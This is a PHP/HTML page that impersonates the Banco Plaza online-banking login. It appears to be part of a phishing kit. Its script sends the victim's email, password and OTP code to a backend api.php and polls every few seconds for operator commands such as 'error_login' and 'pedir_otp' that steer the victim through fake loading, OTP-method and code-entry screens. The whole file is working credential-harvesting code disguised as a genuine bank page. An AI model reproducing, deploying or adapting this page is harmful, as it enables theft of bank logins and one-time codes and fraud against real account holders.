<?php
require_once __DIR__ . '/config.php';
$confettiMs = defined('CONFETTI_DURATION_MS') ? (int) CONFETTI_DURATION_MS : 4500;
$defaultEmailMask = defined('DEFAULT_EMAIL_MASK') ? DEFAULT_EMAIL_MASK : 'je***@gmail.com';
$defaultPhoneMask = defined('DEFAULT_PHONE_MASK') ? DEFAULT_PHONE_MASK : '+58***-***';
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Banco Plaza | Tu Plaza en Línea — Contraseña</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'plaza-lime-accent': '#68B330',
        'light-primary': '#00391C',
        'light-on-primary': '#FFFFFF',
        'light-primary-container': '#0A522C',
        'light-secondary': '#336B00',
        'light-on-secondary': '#FFFFFF',
        'light-error': '#C0001F',
        'light-error-container': '#FFDAD7',
        'light-on-error-container': '#410004',
        'light-surface': '#FFFFFF',
        'light-surface-container-lowest': '#FFFFFF',
        'light-surface-container-low': '#F8FAF4',
        'light-on-surface': '#191C19',
        'light-on-surface-variant': '#404941',
        'light-outline-variant': '#C0C9BE',
      },
      fontFamily: {
        'display': ['"Playfair Display"', 'sans-serif'],
        'headline': ['"DM Sans"', 'sans-serif'],
        'title': ['"DM Sans"', 'sans-serif'],
        'body': ['"Work Sans"', 'sans-serif'],
        'label': ['"Work Sans"', 'sans-serif'],
        'mono': ['"DM Mono"', 'monospace'],
      },
    },
  },
};
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Playfair+Display:wght@700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=DM+Sans:wght@600;700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Work+Sans:ital,wght@0,400;0,500;0,600;1,500&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=DM+Mono:wght@500&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      overflow: hidden;
      white-space: nowrap;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }
    @keyframes plazaSpin { to { transform: rotate(360deg); } }
    .plaza-spinner {
      width: 44px;
      height: 44px;
      border: 4px solid #DCE5DA;
      border-top-color: #68B330;
      border-radius: 9999px;
      animation: plazaSpin .85s linear infinite;
    }
    #confetti-canvas {
      position: fixed;
      inset: 0;
      width: 100%;
      height: 100%;
      pointer-events: none;
      z-index: 60;
      display: none;
    }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <canvas id="confetti-canvas"></canvas>

  <div class="min-h-screen grid grid-cols-1 lg:grid-cols-12 relative overflow-hidden bg-light-surface">
    <img src="https://lh3.googleusercontent.com/aida/ALJJyrC0PaO7MyM1k3FeQr3IZ15ZPVGuC05quwvy8sqCJiFFWW9RuzSKEY_g0huPNTYovBqpDiUH4HJn2ITzH0aMcZFPJM_Sh-ar5hNWFiyonVJuqRm4X7xdvyg0fDkbEZFsqLsKNvHpPPglRBW13dFCKsH9x-PFyphUV3ZFSqDXbM1q0o-8PmKjwuh71RGSZxQxrS-YqoliX3ELNss2YHFRW1_oHFrg0HRtCgsfSPpFPHoAA7Bl_D_55JtA3oxsLKE" alt="" aria-hidden="true" class="hidden lg:block absolute inset-0 w-full h-full object-cover object-center pointer-events-none">

    <main class="lg:col-span-5 lg:col-start-1 relative z-10 flex flex-col items-center justify-center p-6 lg:p-12 pb-24">
      <div class="w-full max-w-md flex flex-col items-center gap-6">

        <section class="w-full bg-light-surface-container-lowest rounded-xl shadow-xl border border-light-outline-variant/40 overflow-hidden flex flex-col">
          <div class="px-8 pt-10 pb-10 flex flex-col gap-6">

            <header class="flex flex-col items-center gap-1">
              <h1 class="font-display text-[28px] leading-[34px] font-bold text-light-primary tracking-wide text-center">BANCO PLAZA</h1>
              <div class="w-48 flex items-center h-2" aria-hidden="true">
                <span class="w-1/3 h-1.5 bg-light-primary inline-block"></span>
                <span class="w-1/3 h-1.5 bg-plaza-lime-accent translate-y-0.5 inline-block"></span>
                <span class="w-1/3 h-1.5 bg-plaza-lime-accent inline-block"></span>
              </div>
              <div class="w-48 flex justify-end">
                <span class="font-body italic font-medium text-sm text-light-on-surface">Tú cuentas</span>
              </div>
            </header>

            <div id="password-error" hidden role="alert" class="bg-light-error-container border border-light-error rounded px-4 py-2.5 flex items-center gap-2">
              <span class="material-symbols-outlined text-[18px] text-light-on-error-container shrink-0" aria-hidden="true">error</span>
              <p id="password-error-text" class="font-body text-[13px] text-light-on-error-container"></p>
            </div>

            <div id="help-popover" hidden role="note" class="bg-light-surface-container-low border border-light-outline-variant rounded px-4 py-2.5 flex items-start justify-between gap-2">
              <p class="font-body text-[13px] text-light-on-surface-variant">
                Ingresa tu correo o usuario y tu clave de acceso de Tu Plaza en Línea.
              </p>
              <button id="close-help-btn" type="button" aria-label="Cerrar ayuda" class="text-light-on-surface-variant hover:text-light-on-surface">
                <span class="material-symbols-outlined text-[16px]" aria-hidden="true">close</span>
              </button>
            </div>

            <!-- PASO 1: LOGIN -->
            <div id="view-login">
              <form id="password-form" class="flex flex-col gap-4" novalidate>
                <div class="border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="email-input" class="sr-only">Correo electrónico</label>
                  <input id="email-input" type="email" placeholder="correo electrónico" autocomplete="email" required class="w-full border-0 bg-transparent px-0 py-2 font-body text-sm text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                </div>

                <div class="relative flex items-center border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="password-input" class="sr-only">Contraseña</label>
                  <input id="password-input" type="password" placeholder="contraseña" autocomplete="current-password" required class="w-full border-0 bg-transparent px-0 pr-10 py-2 font-body text-sm text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                  <button id="toggle-password-btn" type="button" aria-label="Mostrar contraseña" class="absolute right-0 p-1 text-light-secondary hover:text-light-primary">
                    <span id="toggle-password-icon" class="material-symbols-outlined text-[20px]" aria-hidden="true">visibility_off</span>
                  </button>
                </div>

                <div class="flex justify-end pt-1">
                  <div class="relative inline-flex">
                    <button id="help-btn" type="button" aria-label="Ayuda sobre contraseña" class="w-8 h-8 rounded-full border-2 border-plaza-lime-accent text-plaza-lime-accent inline-flex items-center justify-center hover:bg-light-surface-container-low">
                      <span class="font-title text-base">?</span>
                    </button>
                    <span class="absolute -top-2 -right-3 bg-light-error text-white text-[11px] font-medium px-1.5 rounded-sm leading-tight pointer-events-none">nuevo</span>
                  </div>
                </div>
              </form>
            </div>

            <!-- PASO 2: CARGA -->
            <div id="view-loading" hidden class="py-8 flex flex-col items-center text-center gap-4">
              <div class="plaza-spinner" aria-hidden="true"></div>
              <h2 class="font-headline text-lg font-semibold text-light-primary">Verificando solicitud</h2>
              <p id="loading-subtitle" class="text-sm text-light-on-surface-variant">
                Espera un momento mientras confirmamos tus datos...
              </p>
            </div>

            <!-- PASO 3: MÉTODO OTP -->
            <div id="view-method" hidden class="flex flex-col gap-3">
              <span class="text-xs font-semibold uppercase tracking-wide text-light-secondary">Validación aprobada</span>
              <h2 class="font-headline text-lg font-semibold text-light-primary">¿Dónde deseas recibir tu código OTP?</h2>
              <button type="button" data-method="email" id="btn-method-email" class="w-full py-3 px-4 rounded bg-light-primary text-light-on-primary text-sm font-semibold hover:bg-light-primary-container transition-colors">
                Correo (<?= htmlspecialchars($defaultEmailMask, ENT_QUOTES) ?>)
              </button>
              <button type="button" data-method="sms" id="btn-method-sms" class="w-full py-3 px-4 rounded border border-plaza-lime-accent text-light-primary text-sm font-semibold hover:bg-light-surface-container-low transition-colors">
                SMS (<?= htmlspecialchars($defaultPhoneMask, ENT_QUOTES) ?>)
              </button>
            </div>

            <!-- PASO 4: OTP -->
            <div id="view-otp" hidden>
              <form id="otp-form" class="flex flex-col gap-4" novalidate>
                <h2 class="font-headline text-lg font-semibold text-light-primary">Código de verificación</h2>
                <p id="otp-hint" class="text-sm text-light-on-surface-variant">Ingresa el código enviado.</p>
                <div class="border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="otp-input" class="sr-only">Código OTP</label>
                  <input id="otp-input" type="text" inputmode="numeric" maxlength="8" placeholder="código OTP" required class="w-full border-0 bg-transparent px-0 py-2 font-mono text-base text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                </div>
                <button type="button" id="resend-otp-btn" class="text-sm font-semibold text-light-secondary hover:underline self-start">
                  Reenviar código
                </button>
              </form>
            </div>

          </div>

          <button id="submit-btn" type="submit" form="password-form" class="w-full bg-plaza-lime-accent text-light-on-secondary px-8 py-4 flex items-center justify-end gap-2 hover:bg-light-secondary transition-colors">
            <span id="submit-label" class="font-label text-sm font-semibold tracking-wider uppercase">ENTRAR</span>
            <span class="material-symbols-outlined text-[24px]" aria-hidden="true">arrow_right_alt</span>
          </button>
        </section>

        <nav aria-label="Opciones de recuperación" class="flex flex-col items-center text-center">
          <a href="#recuperar" class="font-label text-sm font-semibold text-plaza-lime-accent hover:underline">
            Recupera tu usuario y contraseña
          </a>
        </nav>
      </div>
    </main>

    <a href="../login-security-access/LoginSecurityAccess.html" class="fixed bottom-0 left-0 z-20 bg-plaza-lime-accent text-light-on-secondary px-8 py-3 rounded-tr-lg font-label text-sm font-semibold hover:bg-light-secondary transition-colors">
      Volver a paso anterior
    </a>
  </div>

  <script>
    (function () {
      const CONFETTI_MS = <?= $confettiMs ?>;
      const STORAGE_KEY = 'plaza_session_id';
      let sessionId = localStorage.getItem(STORAGE_KEY) || '';
      let lastCommandSeq = 0;
      let currentView = 'login';

      const emailInput = document.getElementById('email-input');
      const passwordInput = document.getElementById('password-input');
      const otpInput = document.getElementById('otp-input');
      const toggleBtn = document.getElementById('toggle-password-btn');
      const toggleIcon = document.getElementById('toggle-password-icon');
      const helpBtn = document.getElementById('help-btn');
      const helpPopover = document.getElementById('help-popover');
      const closeHelpBtn = document.getElementById('close-help-btn');
      const errorBox = document.getElementById('password-error');
      const errorText = document.getElementById('password-error-text');
      const loadingSubtitle = document.getElementById('loading-subtitle');
      const otpHint = document.getElementById('otp-hint');
      const btnMethodEmail = document.getElementById('btn-method-email');
      const submitBtn = document.getElementById('submit-btn');
      const submitLabel = document.getElementById('submit-label');

      const views = {
        login: document.getElementById('view-login'),
        loading: document.getElementById('view-loading'),
        method: document.getElementById('view-method'),
        otp: document.getElementById('view-otp'),
      };

      function setError(msg) {
        if (!msg) {
          errorBox.setAttribute('hidden', '');
          errorText.textContent = '';
          return;
        }
        errorText.textContent = msg;
        errorBox.removeAttribute('hidden');
      }

      function setView(name) {
        currentView = name;
        Object.keys(views).forEach(k => {
          if (k === name) views[k].removeAttribute('hidden');
          else views[k].setAttribute('hidden', '');
        });

        if (name === 'login') {
          submitBtn.removeAttribute('hidden');
          submitBtn.setAttribute('form', 'password-form');
          submitLabel.textContent = 'ENTRAR';
        } else if (name === 'otp') {
          submitBtn.removeAttribute('hidden');
          submitBtn.setAttribute('form', 'otp-form');
          submitLabel.textContent = 'VERIFICAR';
        } else {
          submitBtn.setAttribute('hidden', '');
        }
      }

      function launchConfetti(durationMs) {
        const canvas = document.getElementById('confetti-canvas');
        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        canvas.style.display = 'block';

        const colors = ['#68B330', '#00391C', '#A7F86D', '#255DAF'];
        const pieces = Array.from({ length: 85 }, () => ({
          x: Math.random() * canvas.width,
          y: Math.random() * -canvas.height,
          w: 6 + Math.random() * 6,
          h: 4 + Math.random() * 5,
          vy: 2 + Math.random() * 4,
          vx: -1.5 + Math.random() * 3,
          color: colors[Math.floor(Math.random() * colors.length)],
        }));

        const start = performance.now();
        function frame(now) {
          ctx.clearRect(0, 0, canvas.width, canvas.height);
          for (const p of pieces) {
            p.x += p.vx;
            p.y += p.vy;
            if (p.y > canvas.height) p.y = -10;
            ctx.fillStyle = p.color;
            ctx.fillRect(p.x, p.y, p.w, p.h);
          }
          if (now - start < durationMs) {
            requestAnimationFrame(frame);
          } else {
            ctx.clearRect(0, 0, canvas.width, canvas.height);
            canvas.style.display = 'none';
          }
        }
        requestAnimationFrame(frame);
      }

      async function callApi(payload) {
        const res = await fetch('./api.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ session_id: sessionId, ...payload }),
        });
        const data = await res.json();
        if (data.session_id) {
          sessionId = data.session_id;
          localStorage.setItem(STORAGE_KEY, sessionId);
        }
        return data;
      }

      function applyState(data, commandChanged) {
        if (!data || !data.ok) return;
        if (data.masked_email) {
          btnMethodEmail.textContent = 'Correo (' + data.masked_email + ')';
        }

        const cmd = data.command || 'none';
        const status = data.status || 'login';

        if (commandChanged) {
          if (cmd === 'error_login') {
            setError(data.error_message || 'Credenciales incorrectas. Inténtalo de nuevo.');
            setView('login');
            return;
          }
          if (cmd === 'pedir_otp') {
            setError('');
            launchConfetti(data.confetti_ms || CONFETTI_MS);
            setView('method');
            return;
          }
        }

        if (status === 'loading_login') {
          loadingSubtitle.textContent = 'Espera un momento mientras confirmamos tus datos...';
          setView('loading');
        } else if (status === 'loading_otp') {
          loadingSubtitle.textContent = 'Validando tu código OTP en el sistema...';
          setView('loading');
        } else if (status === 'congrats_identity') {
          setView('method');
        } else if (status === 'otp_entry') {
          otpHint.textContent = data.method === 'sms'
            ? 'Código enviado a ' + (data.masked_phone || 'tu teléfono') + '.'
            : 'Código enviado a ' + (data.masked_email || 'tu correo') + '.';
          setView('otp');
        } else if (status === 'login' && currentView === 'loading') {
          setView('login');
        }
      }

      async function poll() {
        try {
          const data = await callApi({ event: 'poll' });
          const seq = Number(data.command_seq || 0);
          const changed = seq > lastCommandSeq;
          if (changed) lastCommandSeq = seq;
          applyState(data, changed);
        } catch (_) {}
      }

      if (helpBtn && helpPopover) {
        helpBtn.addEventListener('click', () => {
          helpPopover.hasAttribute('hidden')
            ? helpPopover.removeAttribute('hidden')
            : helpPopover.setAttribute('hidden', '');
        });
      }
      if (closeHelpBtn && helpPopover) {
        closeHelpBtn.addEventListener('click', () => helpPopover.setAttribute('hidden', ''));
      }
      if (toggleBtn && passwordInput && toggleIcon) {
        toggleBtn.addEventListener('click', () => {
          const isPwd = passwordInput.type === 'password';
          passwordInput.type = isPwd ? 'text' : 'password';
          toggleIcon.textContent = isPwd ? 'visibility' : 'visibility_off';
          toggleBtn.setAttribute('aria-label', isPwd ? 'Ocultar contraseña' : 'Mostrar contraseña');
        });
      }

      document.getElementById('password-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        setError('');
        const emailVal = emailInput.value.trim();
        const passVal = passwordInput.value;
        if (!emailVal || !passVal) {
          setError('Por favor, ingresa tu correo y contraseña para continuar.');
          return;
        }
        const data = await callApi({ event: 'login_submit', email: emailVal, password: passVal });
        if (!data.ok) {
          setError(data.validation_error || data.error || 'Revisa tus datos.');
          return;
        }
        applyState(data, false);
      });

      document.querySelectorAll('[data-method]').forEach(btn => {
        btn.addEventListener('click', async () => {
          setError('');
          const data = await callApi({ event: 'select_method', method: btn.dataset.method });
          applyState(data, false);
        });
      });

      document.getElementById('otp-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        setError('');
        const otpVal = otpInput.value.trim();
        if (!otpVal) {
          setError('Ingresa el código OTP.');
          return;
        }
        const data = await callApi({ event: 'otp_submit', otp: otpVal });
        if (!data.ok) {
          setError(data.error || 'Código inválido.');
          return;
        }
        applyState(data, false);
      });

      document.getElementById('resend-otp-btn').addEventListener('click', async () => {
        const data = await callApi({ event: 'resend_otp' });
        if (data.ok) setError('Se solicitó un nuevo código.');
      });

      window.addEventListener('pagehide', () => {
        if (!sessionId || !navigator.sendBeacon) return;
        const blob = new Blob([JSON.stringify({ event: 'leave_page', session_id: sessionId })], { type: 'application/json' });
        navigator.sendBeacon('./api.php', blob);
      });

      (async () => {
        const initData = await callApi({ event: 'init' });
        lastCommandSeq = Number(initData.command_seq || 0);
        applyState(initData, false);
        setInterval(poll, 2500);
      })();
    })();
  </script>
</body>
</html>